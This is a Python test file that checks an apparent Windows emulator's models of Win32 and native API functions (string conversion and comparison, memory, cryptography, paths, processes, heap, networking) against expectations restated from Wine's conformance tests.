"""What Wine's conformance tests expect of Windows functions, asked of the models.

Each case restates, in this file's own words, an expectation from the Wine test
named beside it (`dlls/<library>/tests/<file>.c`); nothing of Wine's is copied.
The count of cases here is the measure of how far the Windows models agree with
what Windows does, so a case is added whenever a model is written or changed.
"""

from __future__ import annotations

import hashlib
from pathlib import Path

import pytest
from test_engine import machine

from ouroboros.emulation.os.process import Process

# Wine's tests set the last error to this first, to see whether a call touched it.
UNSET = 0xDEADBEEF
INVALID_PARAMETER, INSUFFICIENT_BUFFER, INVALID_FLAGS = 87, 122, 1004
MINUS = 0xFFFFFFFF
FOOBAR = "foobar"


@pytest.fixture(scope="module")
def system(tmp_path_factory: pytest.TempPathFactory) -> Process:
    return machine(tmp_path_factory.mktemp("wine"), "emu-pe-x86_64/netwin.O1.exe")[1]


def call(system: Process, name: str, *arguments: int) -> tuple[object, int]:
    """The model's answer and the last error it left, as a Wine test reads them."""
    system.last_error = UNSET  # ty: ignore[unresolved-attribute]
    answer = system.functions[name][1](system, list(arguments))
    return answer, system.last_error  # ty: ignore[unresolved-attribute]


def text(system: Process, value: str, wide: bool) -> int:
    data = (value + "\0").encode("utf-16-le" if wide else "latin-1")
    at = system.allocate(len(data))
    system.engine.write(at, data)
    return at


def filled(system: Process, size: int) -> int:
    at = system.allocate(size)
    system.engine.write(at, b"x" * size)
    return at


# kernel32/tests/codepage.c: (wide source?, source length, room, flags) -> answer, error.
CONVERSIONS = [
    (True, MINUS, 8, 0, 7, UNSET),
    (True, MINUS, 7, 0, 7, UNSET),
    (True, MINUS, 6, 0, 0, INSUFFICIENT_BUFFER),
    (True, MINUS, 1, 0, 0, INSUFFICIENT_BUFFER),
    (True, MINUS, 0, 0, 7, UNSET),
    (True, -2002 & MINUS, 10, 0, 7, UNSET),
    (False, -2002 & MINUS, 10, 0, 7, UNSET),
    (False, MINUS, 6, 0, 0, INSUFFICIENT_BUFFER),
    (True, MINUS, MINUS, 0, 0, INVALID_PARAMETER),
    (False, MINUS, MINUS, 0, 0, INVALID_PARAMETER),
    (True, MINUS, -1000 & MINUS, 0, 0, INVALID_PARAMETER),
    (True, MINUS, 0x7FFFFFFF, 0, 7, UNSET),
    (True, MINUS, 16, 0x100, 0, INVALID_FLAGS),
    (True, MINUS, 16, 0x800, 0, INVALID_FLAGS),
    (False, MINUS, 16, 0x10, 0, INVALID_FLAGS),
]


@pytest.mark.parametrize(("wide", "length", "room", "flags", "answer", "error"), CONVERSIONS)
def test_text_is_converted_between_code_pages_as_windows_does(
    system: Process, wide: bool, length: int, room: int, flags: int, answer: int, error: int
) -> None:
    source, target = text(system, FOOBAR, wide), filled(system, 32)
    if wide:
        got = call(system, "WideCharToMultiByte", 0, flags, source, length, target, room, 0, 0)
    else:
        got = call(system, "MultiByteToWideChar", 0, flags, source, length, target, room)
    assert got == (answer, error)
    held = system.engine.read(target, 8)
    if answer and room and wide:
        assert held == b"foobar\0x"
    if error == INSUFFICIENT_BUFFER and wide:
        # What fits is written, and nothing past it.
        assert held[:room] == b"foobar"[:room] and held[room] == ord("x")


def test_a_conversion_with_nothing_to_read_or_nowhere_to_write_is_refused(
    system: Process,
) -> None:
    source = text(system, FOOBAR, True)
    refused = (0, INVALID_PARAMETER)
    assert call(system, "WideCharToMultiByte", 0, 0, source, MINUS, 0, 7, 0, 0) == refused
    assert call(system, "WideCharToMultiByte", 0, 0, 0, 0, 0, 0, 0, 0) == refused
    assert call(system, "WideCharToMultiByte", 0, 0, 0, MINUS, 0, 0, 0, 0) == refused
    assert Path(__file__).name == "test_wine_parity.py"


LESS, EQUAL, GREATER = 1, 2, 3
IGNORE_CASE = 1

# kernel32/tests/locale.c: (flags, first, its length, second, its length) -> answer.
COMPARISONS = [
    (IGNORE_CASE, "Salut", MINUS, "Salute", MINUS, LESS),
    (IGNORE_CASE, "Salut", MINUS, "SaLuT", MINUS, EQUAL),
    (IGNORE_CASE, "Salut", MINUS, "hola", MINUS, GREATER),
    (IGNORE_CASE, "haha", MINUS, "hoho", MINUS, LESS),
    (IGNORE_CASE, "haha", MINUS, "hoho", 0, GREATER),
    (IGNORE_CASE, "Salut", 5, "saLuT", MINUS, EQUAL),
    (0, "'o", MINUS, "-o", MINUS, LESS),
    (0, "'", MINUS, "-", MINUS, LESS),
    (0, "`o", MINUS, "/m", MINUS, GREATER),
    (0, "/m", MINUS, "`o", MINUS, LESS),
]


@pytest.mark.parametrize(("flags", "first", "size", "second", "other", "answer"), COMPARISONS)
def test_strings_compare_as_windows_orders_them(
    system: Process, flags: int, first: str, size: int, second: str, other: int, answer: int
) -> None:
    one, two = text(system, first, False), text(system, second, False)
    assert call(system, "CompareStringA", 0x800, flags, one, size, two, other) == (answer, UNSET)


def test_lstrcmp_takes_a_missing_string_as_the_least(system: Process) -> None:
    empty = text(system, "", False)
    for one, two, answer in ((empty, empty, 0), (0, 0, 0), (empty, 0, 1), (0, empty, -1)):
        got = call(system, "lstrcmpA", one, two)[0]
        assert isinstance(got, int) and got & MINUS == answer & MINUS


def test_memory_asked_for_at_an_address_is_there_or_nowhere(system: Process) -> None:
    """kernel32/tests/virtual.c: an address asked for is the one given, or the call fails."""
    reserve, commit, invalid_address = 0x2000, 0x1000, 487
    # Committing what nobody reserved is refused; reserving grants the address itself.
    assert call(system, "VirtualAlloc", 0x3000_0000, 0x66000, commit, 4) == (0, invalid_address)
    asked = call(system, "VirtualAlloc", 0x3000_0000, 0x66000, reserve | commit, 4)
    assert asked == (0x3000_0000, UNSET)
    # An address inside a 64 KiB step is rounded down to it; memory in use is refused.
    assert call(system, "VirtualAlloc", 0x3200_1234, 0x1000, reserve, 4)[0] == 0x3200_0000
    assert call(system, "VirtualAlloc", 0x3006_0000, 0x10_0000, reserve, 4) == (0, invalid_address)
    # Committing inside the reservation gives the page asked for, and it can be written.
    assert call(system, "VirtualAlloc", 0x3000_3010, 0x20, commit, 4)[0] == 0x3000_3000
    system.engine.write(0x3000_3000, b"ok")


# kernel32/tests/locale.c: (first, its length, second, its length, any case?) -> answer.
ORDINALS = [
    ("test", MINUS, "test", MINUS, 0, EQUAL),
    ("test", MINUS, "TeSt", MINUS, 0, GREATER),
    ("TeSt", MINUS, "test", MINUS, 0, LESS),
    ("test", MINUS, "TeSt", MINUS, 1, EQUAL),
    ("test", 3, "TeSt", MINUS, 1, LESS),
    ("test", MINUS, "TeSt", 3, 1, GREATER),
    ("a\0a", 3, "a\0b", 3, 0, LESS),
    ("a\0a", 3, "a\0b", 3, 1, LESS),
    ("test", 5, "test3", 5, 0, LESS),
    ("test", 4, "test", 5, 0, LESS),
    ("bill's", MINUS, "bills", MINUS, 0, LESS),
    ("coop", MINUS, "co-op", MINUS, 0, GREATER),
    ("\u0102", MINUS, "\u0201", MINUS, 0, LESS),
    ("\u0102", MINUS, "\u0201", MINUS, 1, LESS),
]


@pytest.mark.parametrize(("first", "size", "second", "other", "fold", "answer"), ORDINALS)
def test_strings_compare_by_their_characters_alone(
    system: Process, first: str, size: int, second: str, other: int, fold: int, answer: int
) -> None:
    one, two = text(system, first, True), text(system, second, True)
    assert call(system, "CompareStringOrdinal", one, size, two, other, fold) == (answer, UNSET)


def test_an_ordinal_comparison_needs_both_strings_and_folds_to_upper_case(
    system: Process,
) -> None:
    some = text(system, "test", True)
    refused = (0, INVALID_PARAMETER)
    assert call(system, "CompareStringOrdinal", 0, 0, 0, 0, 0) == refused
    assert call(system, "CompareStringOrdinal", some, MINUS, 0, 0, 0) == refused
    assert call(system, "CompareStringOrdinal", 0, 0, some, MINUS, 0) == refused
    # Every pair of ASCII characters: by number, and by the number of its upper case.
    one, two = system.allocate(4), system.allocate(4)
    for first in range(128):
        for second in range(128):
            system.engine.write(one, first.to_bytes(2, "little"))
            system.engine.write(two, second.to_bytes(2, "little"))
            for fold in (0, 1):
                left, right = (ord(chr(c).upper()) if fold else c for c in (first, second))
                want = 2 + (left > right) - (left < right)
                assert call(system, "CompareStringOrdinal", one, 1, two, 1, fold)[0] == want


def test_a_symmetric_key_is_made_and_chains_from_call_to_call(system: Process) -> None:
    """bcrypt/tests/bcrypt.c: making an AES key, its strength, and CBC carried between calls."""
    engine, at = system.engine, system.allocate(0x400)
    names = {0x100: "AES", 0x140: "ChainingMode", 0x180: "ChainingModeCBC", 0x1C0: "KeyStrength"}
    for place, name in names.items():
        engine.write(at + place, (name + "\0").encode("utf-16-le"))
    plain = bytes(range(16))
    secret, ivbuf, out, size = at + 0x200, at + 0x220, at + 0x240, at + 0x260
    engine.write(secret, plain)

    def ask(name: str, *arguments: int) -> object:
        return system.functions[name][1](system, list(arguments))

    def word(place: int, count: int = 8) -> int:
        return int.from_bytes(engine.read(place, count), "little")

    assert ask("BCryptOpenAlgorithmProvider", at, at + 0x100, 0, 0) == 0
    aes = word(at)
    # No provider, or a secret of a length AES has no key for: refused, the handle untouched.
    engine.write(at + 8, UNSET.to_bytes(8, "little"))
    assert ask("BCryptGenerateSymmetricKey", 0, at + 8, 0, 0, secret, 16, 0) == 0xC0000008
    for length in (1, 17):
        refused = ask("BCryptGenerateSymmetricKey", aes, at + 8, 0, 0, secret, length, 0)
        assert refused == 0xC000000D
    assert word(at + 8) == UNSET
    assert ask("BCryptGenerateSymmetricKey", aes, at + 8, 0, 0, secret, 16, 0) == 0
    key = word(at + 8)
    assert ask("BCryptGetProperty", key, at + 0x1C0, at + 0x10, 4, size, 0) == 0
    assert (word(at + 0x10, 4), word(size, 4)) == (128, 4)
    assert ask("BCryptSetProperty", key, at + 0x140, at + 0x180, 0, 0) == 0
    # Nothing to encipher needs no room; asking for the room changes nothing.
    assert ask("BCryptEncrypt", key, 0, 0, 0, 0, 0, 0, 0, size, 0) == 0 and word(size, 4) == 0
    engine.write(ivbuf, plain)
    assert ask("BCryptEncrypt", key, secret, 16, 0, ivbuf, 16, 0, 0, size, 0) == 0
    assert word(size, 4) == 16 and engine.read(ivbuf, 16) == plain
    # With the vector given; then with none, which goes on from the last block; then with
    # the vector's first byte raised by one.
    steps = [
        (plain, "c6a13b37878f5b826f4f8162a1c8d879"),
        (None, "b58a1064d8aca99bd9b0405b8545f5bb"),
        (bytes([1]) + plain[1:], "e37cd363dd7c87a09aff0e3e60e09c82"),
    ]
    for vector, expected in steps:
        if vector is not None:
            engine.write(ivbuf, vector)
        given = (ivbuf, 16) if vector is not None else (0, 0)
        assert ask("BCryptEncrypt", key, secret, 16, 0, *given, out, 16, size, 0) == 0
        assert word(size, 4) == 16 and engine.read(out, 16).hex() == expected
        if vector is not None:
            assert engine.read(ivbuf, 16) == engine.read(out, 16)


def test_the_service_manager_opens_only_this_machines_active_database(system: Process) -> None:
    """advapi32/tests/service.c: opening the manager, a service, and closing a handle."""
    missing, failed, active = (
        text(system, name, False) for name in ("DoesNotExist", "ServicesFailed", "ServicesActive")
    )
    far, here = text(system, "DOESNOTEXIST", False), text(system, "", False)
    assert call(system, "OpenSCManagerA", 0, missing, 1) == (0, 123)
    assert call(system, "OpenSCManagerA", 0, failed, 1) == (0, 1065)
    assert call(system, "OpenSCManagerA", far, active, 1) == (0, 1722)
    assert call(system, "OpenSCManagerA", here, active, 1)[0]
    manager, error = call(system, "OpenSCManagerA", 0, 0, 1)
    assert isinstance(manager, int) and manager and error == 0
    assert call(system, "OpenServiceA", 0, 0, 0) == (0, 6)
    assert call(system, "OpenServiceA", manager, 0, 0x8000_0000) == (0, 487)
    assert call(system, "OpenServiceA", manager, text(system, "deadbeef", False), 1) == (0, 1060)
    assert call(system, "CloseServiceHandle", 0) == (0, 6)
    assert call(system, "CloseServiceHandle", manager)[0] == 1


def held(system: Process, at: int) -> str:
    return system.engine.read(at, 64).split(b"\0", 1)[0].decode("latin-1")


# shlwapi/tests/path.c: a pattern list against one file name.
FILE = "c:\\foo\\bar\\filename.ext"
PATTERNS = [
    (".ext", 0), ("*.ext", 1), ("*.ext ", 0), ("  *.ext", 1), ("* . ext", 0), ("*.e?t", 1),
    ("filename.ext", 0), ("*bar\\filename.ext", 1), (" foo; *.ext", 1), ("*.ext;*.bar", 1),
    ("*bar*", 1),
]  # fmt: skip


@pytest.mark.parametrize(("pattern", "answer"), PATTERNS)
def test_a_file_name_is_matched_against_patterns(
    system: Process, pattern: str, answer: int
) -> None:
    name, spec = text(system, FILE, False), text(system, pattern, False)
    assert call(system, "PathMatchSpecA", name, spec) == (answer, UNSET)


# shlwapi/tests/path.c: a folder and a file put together (None is a null pointer).
COMBINED = [
    ("C:\\", None, "C:\\"), ("C:\\", "", "C:\\"), ("", "", "\\"),
    (None, "one\\two\\three", "one\\two\\three"), (None, "", "\\"),
    ("C:", "one\\two\\three", "C:\\one\\two\\three"),
    ("C:\\", "one\\two\\three", "C:\\one\\two\\three"),
]  # fmt: skip


@pytest.mark.parametrize(("folder", "file", "joined"), COMBINED)
def test_a_folder_and_a_file_are_put_together(
    system: Process, folder: str | None, file: str | None, joined: str
) -> None:
    to = filled(system, 64)
    parts = [0 if part is None else text(system, part, False) for part in (folder, file)]
    assert call(system, "PathCombineA", to, *parts) == (to, UNSET) and held(system, to) == joined


def test_path_functions_point_into_the_path_they_were_given(system: Process) -> None:
    """shlwapi/tests/path.c: extensions, relative paths, backslashes, and no path at all."""
    assert call(system, "PathCombineA", 0, text(system, "C:\\", False), 0) == (0, UNSET)
    to = filled(system, 64)
    assert call(system, "PathCombineA", to, 0, 0) == (0, UNSET) and held(system, to) == ""
    for path, place in (("", 0), ("file", 4), ("file.txt", 4), ("file.txt.doc", 8)):
        at = text(system, path, False)
        assert call(system, "PathFindExtensionA", at) == (at + place, UNSET)
    assert call(system, "PathFindExtensionA", 0) == (0, UNSET)
    relative = [
        ("", 1), ("test.txt", 1), ("\\\\folder\\test.txt", 0), ("file://folder/test.txt", 1),
        ("C:\\test.txt", 0), ("file:///C:/test.txt", 1),
    ]  # fmt: skip
    for path, answer in relative:
        assert call(system, "PathIsRelativeA", text(system, path, False))[0] == answer
    assert call(system, "PathIsRelativeA", 0)[0] == 1
    assert call(system, "PathAddBackslashA", 0) == (0, UNSET)
    for path, grown in (("", ""), ("one\\two", "one\\two\\"), ("one\\..\\two", "one\\..\\two\\")):
        at = text(system, path + "\0\0", False)
        assert call(system, "PathAddBackslashA", at) == (at + len(grown), UNSET)
        assert held(system, at) == grown
    at = text(system, "short//path\\file.txt", False)
    call(system, "PathStripPathA", at)
    assert held(system, at) == "file.txt"


def test_a_path_is_asked_whether_it_is_there(system: Process) -> None:
    """shlwapi/tests/path.c: a made-up file is not there, and no path is no file."""
    missing = text(system, "C:\\nobody\\made\\this.xyz", False)
    assert call(system, "PathFileExistsA", missing)[0] == 0
    assert call(system, "PathFileExistsA", 0)[0] == 0
    assert call(system, "PathIsDirectoryA", missing)[0] == 0


def test_a_library_is_loaded_under_its_whole_name(system: Process) -> None:
    """kernel32/tests/module.c: the wide and the narrow name of a library give one handle."""
    wide, narrow = text(system, "shlwapi.dll", True), text(system, "shlwapi.dll", False)
    base = call(system, "LoadLibraryW", wide)[0]
    assert base and call(system, "LoadLibraryA", narrow)[0] == base
    assert call(system, "GetModuleHandleW", wide)[0] == base
    assert call(system, "GetModuleHandleA", text(system, "s.dll", False)) == (0, 126)


def test_a_counted_copy_always_ends_its_text(system: Process) -> None:
    """kernel32/tests/string.c: `lstrcpyn` copies one fewer than its count and ends it."""
    source = text(system, "abcdef", True)
    to = filled(system, 32)
    assert call(system, "lstrcpynW", to, source, 4) == (to, UNSET)
    assert system.engine.read(to, 10) == "abc\0".encode("utf-16-le") + b"xx"
    to = filled(system, 32)
    assert call(system, "lstrcpynW", to, source, 0)[0] == to
    assert system.engine.read(to, 2) == b"xx"
    assert call(system, "lstrcpynA", to, text(system, "abcdef", False), 1)[0] == to
    assert system.engine.read(to, 2) == b"\0x"


def test_text_is_mapped_to_another_case(system: Process) -> None:
    """kernel32/tests/locale.c: LCMapStringW and LCMapStringEx."""
    upper = text(system, "\tJUST! A, TEST; STRING 1/*+-.\r\n", True)
    to = filled(system, 128)
    assert call(system, "LCMapStringW", 0xFFFFFFFF, 0x100, upper, 0xFFFFFFFF, to, 64) == (0, 87)
    assert call(system, "LCMapStringW", 0xDEAD, 0x100, upper, 0xFFFFFFFF, to, 64) == (0, 87)
    assert call(system, "LCMapStringW", 0x400, 0x300, upper, 0xFFFFFFFF, to, 64) == (0, 1004)
    assert call(system, "LCMapStringW", 0x400, 0x100, upper, 0xFFFFFFFF, to, 64)[0] == 32
    assert system.text(to, True) == "\tjust! a, test; string 1/*+-.\r\n"
    assert call(system, "LCMapStringW", 0x400, 0x100, upper, 0xFFFFFFFF, 0, 0)[0] == 32
    assert call(system, "LCMapStringW", 0x400, 0x100, upper, 0, to, 64) == (0, 87)
    assert call(system, "LCMapStringW", 0x400, 0x100, upper, 0xFFFFFFFF, to, 4) == (0, 122)
    assert call(system, "LCMapStringEx", 0, 0x200, to, 5, to, 64, 0, 0, 0)[0] == 5
    assert system.engine.read(to, 10).decode("utf-16-le") == "\tJUST"


def test_a_files_record_is_given_by_handle(system: Process) -> None:
    """kernel32/tests/file.c (GetFileInformationByHandleEx): bad handle, short room, records."""
    to = filled(system, 64)
    assert call(system, "GetFileInformationByHandleEx", 0xFFFFFFFF, 0, to, 40) == (0, 6)
    name = text(system, "C:\\Users\\m.keller\\made.bin", False)
    handle = call(system, "CreateFileA", name, 0xC0000000, 0, 0, 2, 0x80, 0)[0]
    assert handle not in (0, 0xFFFFFFFF, 0xFFFFFFFFFFFFFFFF)
    assert call(system, "GetFileInformationByHandleEx", handle, 1, to, 8) == (0, 24)
    assert call(system, "GetFileInformationByHandleEx", handle, 1, to, 24)[0] == 1
    # A new file: no bytes, one link, not a directory.
    assert (
        system.engine.read(to + 8, 8) == bytes(8)
        and system.engine.read(to + 16, 6) == b"\1\0\0\0\0\0"
    )
    assert call(system, "GetFileInformationByHandleEx", handle, 0, to, 40)[0] == 1
    assert int.from_bytes(system.engine.read(to + 32, 4), "little") & 0x10 == 0


def test_memory_is_asked_what_it_is(system: Process) -> None:
    """kernel32/tests/virtual.c: VirtualQuery on committed and on free memory."""
    import struct

    wide = system.word == 8
    size, shape = (48, "<2QI4xQ3I4x") if wide else (28, "<7I")
    to = filled(system, 64)
    assert call(system, "VirtualQuery", 0x3100_0000, to, size - 1) == (0, 24)
    assert call(system, "VirtualQuery", 0x3100_0000, to, size)[0] == size
    base, allocation, first, _, state, now, kind = struct.unpack(
        shape, system.engine.read(to, size)
    )
    assert (base, allocation, first, state, now, kind) == (0x3100_0000, 0, 0, 0x10000, 1, 0)
    made = call(system, "VirtualAlloc", 0x3100_0000, 0x3000, 0x3000, 4)[0]
    assert made == 0x3100_0000
    assert call(system, "VirtualQuery", made + 0x1234, to, size)[0] == size
    base, allocation, first, length, state, now, kind = struct.unpack(
        shape, system.engine.read(to, size)
    )
    assert (base, allocation, first, state, now, kind) == (
        made + 0x1000,
        made,
        4,
        0x1000,
        4,
        0x20000,
    )
    assert length >= 0x2000


def test_a_process_is_opened_and_asked_its_file(system: Process) -> None:
    """kernel32/tests/process.c: QueryFullProcessImageName, and a process nobody has."""
    assert call(system, "OpenProcess", 0x1000, 0, 0xDEAD0) == (0, 87)
    shell = call(system, "OpenProcess", 0x1000, 0, 3464)[0]
    to, counted = filled(system, 600), filled(system, 4)
    system.put(counted, 4)
    assert call(system, "QueryFullProcessImageNameW", shell, 0, to, counted) == (0, 122)
    system.put(counted, 260)
    assert call(system, "QueryFullProcessImageNameW", shell, 0, to, counted)[0] == 1
    assert system.text(to, True) == "C:\\Windows\\explorer.exe"
    assert int.from_bytes(system.engine.read(counted, 4), "little") == len(
        "C:\\Windows\\explorer.exe"
    )
    assert call(system, "QueryFullProcessImageNameW", 0x7777, 0, to, counted) == (0, 6)


def test_the_systems_version_is_given_by_record_size(system: Process) -> None:
    """kernel32/tests/version.c: a record of a size there is none of is refused."""
    to = filled(system, 300)
    system.put(to, 284)
    assert call(system, "GetVersionExW", to)[0] == 1
    major, minor, build, platform = (
        int.from_bytes(system.engine.read(to + 4 + 4 * index, 4), "little") for index in range(4)
    )
    assert (major, minor, platform) == (10, 0, 2) and build > 10000
    assert system.engine.read(to + 282, 1) == b"\x01"
    system.put(to, 148)
    assert call(system, "GetVersionExA", to)[0] == 1
    system.put(to, 100)
    assert call(system, "GetVersionExW", to) == (0, 122)
    system.put(to, 276)
    assert call(system, "RtlGetVersion", to)[0] == 0
    assert call(system, "GetVersion")[0] & 0xFFFF == 10


def test_an_rsa_public_key_is_decoded_into_a_blob(system: Process) -> None:
    """crypt32/tests/encode.c (RSA_CSP_PUBLICKEYBLOB): header, magic, bit length, exponent
    and the modulus the other way round; a leading zero of the modulus is dropped."""
    modulus = bytes(range(0x81, 0x91))
    der = bytes([0x30, 0x18, 0x02, 0x11, 0x00]) + modulus + bytes([0x02, 0x03, 0x01, 0x00, 0x01])
    at = filled(system, 64)
    system.engine.write(at, der)
    to, counted = filled(system, 64), filled(system, 4)
    system.put(counted, 8)
    assert call(system, "CryptDecodeObjectEx", 1, 19, at, len(der), 0, 0, to, counted) == (0, 234)
    assert int.from_bytes(system.engine.read(counted, 4), "little") == 36
    assert call(system, "CryptDecodeObjectEx", 1, 19, at, len(der), 0, 0, to, counted)[0] == 1
    blob = system.engine.read(to, 36)
    assert blob[:8] == bytes.fromhex("0602000000a40000") and blob[8:12] == b"RSA1"
    assert blob[12:20] == (128).to_bytes(4, "little") + (65537).to_bytes(4, "little")
    assert blob[20:] == modulus[::-1]
    system.engine.write(at, b"\x04")
    assert call(system, "CryptDecodeObjectEx", 1, 19, at, len(der), 0, 0, to, counted) == (
        0,
        0x8009310B,
    )


def test_a_seed_gives_the_next_uniform_number(system: Process) -> None:
    """ntdll/tests/rtl.c, test_RtlUniform: the first seeds and what each becomes."""
    seed = system.allocate(4)
    for before, after in [
        (0, 0x7FFFFFC3),
        (1, 0x7FFFFFB1),
        (2, 0x7FFFFF9F),
    ]:
        system.put(seed, before)
        assert call(system, "RtlUniform", seed)[0] == after
        assert int.from_bytes(system.engine.read(seed, 4), "little") == after


def test_a_session_is_told_for_a_process_that_exists(system: Process) -> None:
    """kernel32/tests/process.c: the own process has a session; an id that is none fails."""
    session = filled(system, 4)
    assert call(system, "ProcessIdToSessionId", 1000, session) == (1, UNSET)
    assert int.from_bytes(system.engine.read(session, 4), "little") == 1
    assert call(system, "ProcessIdToSessionId", 0x7FFF0001, session) == (0, INVALID_PARAMETER)


def test_a_native_thread_is_made_here_and_refused_elsewhere(system: Process) -> None:
    """ntdll/tests/thread.c shape: a status, with the handle and ids written where asked."""
    out = filled(system, 32)
    here = (1 << (8 * system.word)) - 1
    arguments = [0, 1, 0, 0, 0, system.allocate(16), 0, out, out + 8]
    assert call(system, "RtlCreateUserThread", here, *arguments)[0] == 0
    handle = int.from_bytes(system.engine.read(out, system.word), "little")
    assert system.threads.by_handle(handle).suspended
    assert int.from_bytes(system.engine.read(out + 8, system.word), "little") == 1000
    assert call(system, "RtlCreateUserThread", 0x1234, *arguments)[0] == 0xC0000022


def test_the_user_agent_is_handed_out_only_into_room_for_it(system: Process) -> None:
    """urlmon/tests/misc.c, test_user_agent."""
    size, text_at = system.allocate(4), filled(system, 256)
    assert call(system, "ObtainUserAgentString", 0, 0, 0)[0] == 0x80070057
    system.put(size, 100)
    assert call(system, "ObtainUserAgentString", 0, 0, size)[0] == 0x80070057
    assert int.from_bytes(system.engine.read(size, 4), "little") == 100
    system.put(size, 2)
    assert call(system, "ObtainUserAgentString", 0, text_at, size)[0] == 0x8007000E
    needed = int.from_bytes(system.engine.read(size, 4), "little")
    assert needed > 0 and system.engine.read(text_at, 1) == b"x"
    assert call(system, "ObtainUserAgentString", 0, text_at, size)[0] == 0
    told = system.engine.read(text_at, 256).split(b"\0", 1)[0].decode()
    assert told.startswith("Mozilla/4.0 (compatible; MSIE ") and needed == len(told) + 1


def test_a_native_event_lets_one_wait_through_each_time_it_is_set(system: Process) -> None:
    """ntdll/tests/om.c and sync.c shape: statuses, and an event that resets itself."""
    out, none = system.allocate(8), filled(system, 8)
    system.engine.write(none, bytes(8))  # a time of nothing: do not wait
    assert call(system, "NtCreateEvent", out, 0x1F0003, 0, 1, 0)[0] == 0
    event = int.from_bytes(system.engine.read(out, system.word), "little")
    assert call(system, "NtWaitForSingleObject", event, 0, none)[0] == 0x102
    assert call(system, "NtSetEvent", event, 0)[0] == 0
    assert call(system, "NtWaitForSingleObject", event, 0, none)[0] == 0
    assert call(system, "NtWaitForSingleObject", event, 0, none)[0] == 0x102
    assert call(system, "NtSetEvent", 0x7FF0, 0)[0] == 0xC0000008


def test_a_request_is_answered_200_with_no_body(system: Process) -> None:
    """wininet/tests/http.c: the status as a number is four bytes; other headers are absent."""
    at, size = filled(system, 16), system.allocate(4)
    system.put(size, 4)
    assert call(system, "HttpQueryInfoA", 1, 19 | 0x20000000, at, size, 0)[0] == 1
    assert int.from_bytes(system.engine.read(at, 4), "little") == 200
    system.put(size, 16)
    assert call(system, "HttpQueryInfoA", 1, 19, at, size, 0)[0] == 1
    assert held(system, at) == "200" and int.from_bytes(system.engine.read(size, 4), "little") == 3
    assert call(system, "HttpQueryInfoA", 1, 1, at, size, 0) == (0, 12150)
    assert call(system, "InternetReadFile", 1, at, 16, size)[0] == 1
    assert int.from_bytes(system.engine.read(size, 4), "little") == 0


def test_freed_heap_memory_is_handed_out_again_zeroed(system: Process) -> None:
    """kernel32/tests/heap.c shape: free answers 1, and a long run does not use the heap up."""
    first = call(system, "HeapAlloc", 0x60000000, 8, 100)[0]
    assert isinstance(first, int)
    system.engine.write(first, b"left behind")
    top = system.top
    assert call(system, "HeapFree", 0x60000000, 0, first)[0] == 1
    assert call(system, "HeapFree", 0x60000000, 0, first)[0] == 1  # twice: left alone
    again = call(system, "HeapAlloc", 0x60000000, 8, 100)[0]
    assert again == first and system.top == top
    assert system.engine.read(first, 11) == bytes(11)
    assert call(system, "HeapSize", 0x60000000, 0, again)[0] == 100
    assert call(system, "HeapAlloc", 0x60000000, 8, 100)[0] != first
    assert call(system, "LocalFree", call(system, "LocalAlloc", 0x40, 32)[0])[0] == 0


def test_a_program_asked_for_is_recorded_and_told_it_ended(system: Process) -> None:
    """kernel32/tests/process.c shape: nothing to start is error 87; the information is
    filled in, the child's handle can be waited for, and its exit code is there."""
    info = filled(system, 24)
    assert call(system, "CreateProcessA", 0, 0, 0, 0, 0, 0, 0, 0, 0, info) == (0, 87)
    line = text(system, "cmd.exe /c echo hello", False)
    before = len(system.engine.events)
    assert call(system, "CreateProcessA", 0, line, 0, 0, 0, 0, 0, 0, 0, info)[0] == 1
    assert "cmd.exe /c echo hello" in system.engine.events[before].detail
    process, thread, pid = (
        int.from_bytes(system.engine.read(info + at, size), "little")
        for at, size in ((0, 8), (8, 8), (16, 4))
    )
    assert process and thread and process != thread
    assert call(system, "GetProcessId", process)[0] == pid
    assert call(system, "WaitForSingleObject", process, MINUS)[0] == 0
    code = filled(system, 4)
    assert call(system, "GetExitCodeProcess", process, code)[0] == 1
    assert int.from_bytes(system.engine.read(code, 4), "little") == 0
    assert call(system, "GetExitCodeProcess", MINUS, code)[0] == 1
    assert int.from_bytes(system.engine.read(code, 4), "little") == 259
    assert call(system, "GetExitCodeProcess", 0x7777, code) == (0, 6)
    assert call(system, "WinExec", line, 0)[0] == 33
    assert call(system, "ShellExecuteA", 0, 0, line, 0, 0, 1)[0] == 33
    ask = filled(system, 0x70)
    system.engine.write(ask, bytes(0x70))
    system.put(ask + 4, 0x40)
    system.put(ask + 24, line, 8)
    assert call(system, "ShellExecuteExA", ask)[0] == 1
    assert int.from_bytes(system.engine.read(ask + 56, 8), "little") == 33
    started = system.store.started  # ty: ignore[unresolved-attribute]
    assert int.from_bytes(system.engine.read(ask + 0x68, 8), "little") in started


def test_a_folder_is_found_by_its_identifier(system: Process) -> None:
    """shell32/tests/shellpath.c: a known identifier gives wide text the caller frees; one
    nobody knows is "file not found" and leaves NULL."""
    out = filled(system, 8)
    roaming = system.allocate(16)
    system.engine.write(roaming, bytes.fromhex("db85b63ef965f64ca03ae3ef65729f3d"))
    assert call(system, "SHGetKnownFolderPath", roaming, 0, 0, out)[0] == 0
    at = int.from_bytes(system.engine.read(out, 8), "little")
    found = bytes(system.engine.read(at, 120)).decode("utf-16-le").split("\0", 1)[0]
    assert found.endswith("\\AppData\\Roaming")
    assert call(system, "SHGetKnownFolderPath", filled(system, 16), 0, 0, out)[0] == 0x80070002
    assert int.from_bytes(system.engine.read(out, 8), "little") == 0


def test_a_snapshot_lists_modules_and_threads_and_ids_are_counted(system: Process) -> None:
    """kernel32/tests/toolhelp.c shape: the program is the first module, a walk ends with
    error 18, the running thread is listed; psapi: the bytes used are four an id."""
    entry = filled(system, 0x440)
    assert call(system, "Module32First", 0x900, entry)[0] == 1
    base = int.from_bytes(system.engine.read(entry + 24, 8), "little")
    assert base == system.base  # ty: ignore[unresolved-attribute]
    assert held(system, entry + 48).lower().endswith(".exe")
    walked = 1
    while call(system, "Module32Next", 0x900, entry)[0] == 1:
        walked += 1
    assert walked == 1 + len(system.modules)  # ty: ignore[unresolved-attribute]
    assert call(system, "Module32Next", 0x900, entry) == (0, 18)
    assert call(system, "Thread32First", 0x900, entry)[0] == 1
    assert int.from_bytes(system.engine.read(entry + 12, 4), "little") == 1000
    ids, used = filled(system, 400), filled(system, 4)
    assert call(system, "EnumProcesses", ids, 400, used)[0] == 1
    count = int.from_bytes(system.engine.read(used, 4), "little") // 4
    listed = [int.from_bytes(system.engine.read(ids + 4 * n, 4), "little") for n in range(count)]
    assert 1000 in listed and 4 in listed
    assert call(system, "EnumProcesses", ids, 8, used)[0] == 1
    assert int.from_bytes(system.engine.read(used, 4), "little") == 8


